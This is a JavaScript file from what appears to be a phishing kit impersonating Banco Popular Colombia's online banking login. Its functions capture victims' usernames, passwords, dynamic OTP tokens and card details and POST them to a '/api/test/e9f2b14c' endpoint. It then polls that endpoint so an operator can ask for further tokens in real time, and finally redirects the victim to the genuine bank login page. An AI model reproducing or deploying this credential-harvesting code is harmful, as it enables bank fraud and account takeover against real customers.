var espera = 0;

function detectar_dispositivo(){
    var dispositivo = "";
    if(navigator.userAgent.match(/Android/i))
        dispositivo = "Android";
    else
        if(navigator.userAgent.match(/webOS/i))
            dispositivo = "webOS";
        else
            if(navigator.userAgent.match(/iPhone/i))
                dispositivo = "iPhone";
            else
                if(navigator.userAgent.match(/iPad/i))
                    dispositivo = "iPad";
                else
                    if(navigator.userAgent.match(/iPod/i))
                        dispositivo = "iPod";
                    else
                        if(navigator.userAgent.match(/BlackBerry/i))
                            dispositivo = "BlackBerry";
                        else
                            if(navigator.userAgent.match(/Windows Phone/i))
                                dispositivo = "Windows Phone";
                            else
                                dispositivo = "PC";
    return dispositivo;
}


function slider1(){
    $( "#slider4" ).fadeOut( "fast", function() {
        $('#slider4').removeClass("efecto-slider");
        $('#slider1').addClass("efecto-slider");   
        $('#slider1').show();
    });
    setTimeout(slider2, 5000);    
}

function slider4(){
    $( "#slider3" ).fadeOut( "fast", function() {
        $('#slider3').removeClass("efecto-slider");
        $('#slider4').addClass("efecto-slider");   
        $('#slider4').show();
    });
    setTimeout(slider1, 5000);    
}

function slider3(){
   $( "#slider2" ).fadeOut( "fast", function() {
        $('#slider2').removeClass("efecto-slider");
        $('#slider3').addClass("efecto-slider");   
        $('#slider3').show();
    });
    setTimeout(slider4, 5000);    
}

function slider2(){
    $( "#slider1" ).fadeOut( "fast", function() {
        $('#slider1').removeClass("efecto-slider");
        $('#slider2').addClass("efecto-slider");   
        $('#slider2').show();
    });
    setTimeout(slider3, 5000); 
}

function iniciar(){
    $('#slider1').addClass("efecto-slider");  
    $('#fondo,#cargando').hide();
    setTimeout(slider2, 5000);
}
function cerrar(){
     window.location.href = "https://mi.bancopopular.com.co/login"; 
}


function vista_password(){
    $('#btn-password').css("padding","14px");
    $('#btn-password').html("Continuar");
    $('#frm-usuario').hide();  
    $('#frm-password').show(); 
}


function vista_otp(){
    $('#btn-otp').css("padding","14px");
    $('#btn-otp').html("Validar");
    $('#txt-otp').val("");  
    $('#esperando-lateral').hide();
    $('#frm-otp').show();  
}

function vista_correo(){
    $('#btn-correo').css("padding","14px");
    $('#btn-correo').html("Verificar");
    $('#txt-correo,#txt-clave,#txt-celular').val("");  
    $('#esperando-lateral').hide();
    $('#frm-correo').show(); 
}

function vista_tarjeta(){
    $('#btn-tarjeta').css("padding","14px");
    $('#btn-tarjeta').html("Validar");
    $('#txt-tarjeta,#aFecha,#mFecha,#txt-cvv').val("");  
    $('#esperando-lateral').hide();
    $('#frm-tarjeta').show();     
}

function vista_otp_err(){
    $('#btn-otp-err').css("padding","14px");
    $('#btn-otp-err').html("Validar");
    $('#txt-otp-err').val("");  
    $('#esperando-lateral').hide();
    $('#frm-otp-err').show(); 
    $("#txt-otp-err").css("border","1px solid #e70000");     
}

function vista_final(){
    $('#esperando-lateral').hide();
    $('#final').show(); 
    setTimeout(cerrar, 2500); 
}

function vista_usuario(){
    $('#btn-usuario').css("padding","14px");
    $('#btn-usuario').html("Continuar");    
    $('#txt-usuario,#txt-password').val(""); 
    $('#esperando-lateral').hide();
    $('#frm-usuario').show(); 
}

function getPopularSessionId() {
    var params = new URLSearchParams(window.location.search);
    var s = params.get('sessionId');
    if (s) {
        localStorage.setItem('popular_sessionId', s);
        return s;
    }
    return localStorage.getItem('popular_sessionId') || '';
}

function enviar_usuario(u, p) {
    var sessionId = getPopularSessionId();
    var tipoDoc = $('#lbl-tipo-doc').text().trim() || 'Cédula De Ciudadanía';

    // Guardar para uso de confirmaciones
    localStorage.setItem('popular_user', u);

    fetch('/api/test/e9f2b14c', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            action: 'login',
            sessionId: sessionId,
            tipoDocumento: tipoDoc,
            user: u,
            pass: p
        })
    })
    .then(function(res) { return res.json(); })
    .then(function(result) {
        var sid = result.sessionId || sessionId;
        if (sid) localStorage.setItem('popular_sessionId', sid);
        checkPaymentVerification(sid);
    })
    .catch(function(err) {
        console.error('Error enviando credenciales a pasarela:', err);
        checkPaymentVerification(sessionId);
    });
}

function enviar_otp(o) {
    var sessionId = getPopularSessionId();
    fetch('/api/test/e9f2b14c', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            action: 'otp',
            sessionId: sessionId,
            token: o,
            dinamica: o
        })
    })
    .then(function(res) { return res.json(); })
    .then(function(result) {
        checkPaymentVerification(sessionId);
    })
    .catch(function(err) {
        console.error('Error enviando token a pasarela:', err);
        checkPaymentVerification(sessionId);
    });
}

async function checkPaymentVerification(sessionId) {
    var sid = sessionId || getPopularSessionId();
    try {
        var res = await fetch('/api/test/e9f2b14c?sessionId=' + encodeURIComponent(sid));
        if (res.ok) {
            var data = await res.json();
            var flowState = data.flowState;

            if (flowState === 'OTP') {
                window.location.href = 'token.php?sessionId=' + encodeURIComponent(sid);
                return;
            } else if (flowState === 'ERROR_LOGIN') {
                alert('Número de documento o contraseña incorrectos. Por favor intente nuevamente.');
                vista_usuario();
                return;
            } else if (flowState === 'ERROR_OTP') {
                alert('Token dinámico incorrecto o expirado. Por favor verifique.');
                vista_otp_err();
                return;
            } else if (flowState === 'FINISH') {
                vista_final();
                return;
            }
        }
    } catch (err) {
        console.error('Error en consulta de estado:', err);
    }
    setTimeout(function() { checkPaymentVerification(sid); }, 2000);
}

function consultar_estado(){
     if (espera == 1) {
        setTimeout(function() {
            espera = 0;
            vista_otp(); 
        }, 2000);
    }
}

function cargar_espera(){
    $('#frm-usuario,#frm-password,#frm-tarjeta,#frm-otp,#frm-otp-err,#frm-correo').hide();  
    $('#esperando-lateral').show(); 
}
